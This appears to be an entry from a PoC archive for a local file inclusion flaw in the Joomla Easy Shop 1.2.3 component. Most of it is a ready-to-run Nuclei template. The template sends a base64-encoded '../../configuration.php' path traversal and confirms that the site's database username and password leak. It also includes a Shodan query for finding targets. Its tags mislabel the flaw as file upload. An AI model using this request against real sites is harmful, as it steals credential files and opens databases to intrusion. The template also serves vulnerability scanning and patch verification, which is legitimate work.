---
title: 'joomla-easyshop-lfi: Joomla! Component Easy Shop 1.2.3 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: joomla
product: Joomla! Component Easy Shop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-easyshop-lfi.yaml
biupoc_url: https://poc.biu.life/ti/ABoLYFTjjSxEk33A_1ZYXJ_r_Cyt_aoNMP0az5t1sj1zUF9mN6ZJQEejwFutpBt8NxQj541UPof67-qQEMopd7Aefe6n2b3EQh_znVcmCXDKgqZZUZI3cerM4VM6oUE
references:
- https://www.exploit-db.com/exploits/46219
- https://privdayz.com/exploits/joomla-component-easy-shop-1-2-3-local-file-inclusion/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_easyshop_lfi/
---

# joomla-easyshop-lfi: Joomla! Component Easy Shop 1.2.3 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ABoLYFTjjSxEk33A_1ZYXJ_r_Cyt_aoNMP0az5t1sj1zUF9mN6ZJQEejwFutpBt8NxQj541UPof67-qQEMopd7Aefe6n2b3EQh_znVcmCXDKgqZZUZI3cerM4VM6oUE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Joomla! Component Easy Shop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Joomla! component Easy Shop version 1.2.3 is vulnerable to Local File Inclusion (LFI) attacks.

## PoC

```yaml
id: joomla-easyshop-lfi

info:
  name: Joomla! Component Easy Shop 1.2.3 - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: |
    The Joomla! component Easy Shop version 1.2.3 is vulnerable to Local File Inclusion (LFI) attacks.
  reference:
    - https://blog.csdn.net/weixin_42628854/article/details/136036109
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.component:"Joomla"
  tags: cnvd,cnvd2023,file-upload,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?option=com_easyshop&task=ajax.loadImage&file=Li4vLi4vY29uZmlndXJhdGlvbi5waHA="

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "<?php", "class JConfig {")'
          - 'contains_any(body, "$user", "$password", "$dbtype")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100fc7660c09e1c4d5405fd07be8b9e4757af9c92dd725764011af0cb383c4b777a02206d7eee530e946e27674aa99a35b55ae2711cd8e1e1f9f91b3335a1980be84826:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-easyshop-lfi-joomla-component-easy-shop-1-2-3-local-file-inclusion.yaml`](../../pocs/2025/2025_joomla-easyshop-lfi-joomla-component-easy-shop-1-2-3-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-easyshop-lfi.yaml
- https://www.exploit-db.com/exploits/46219
- https://privdayz.com/exploits/joomla-component-easy-shop-1-2-3-local-file-inclusion/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_easyshop_lfi/
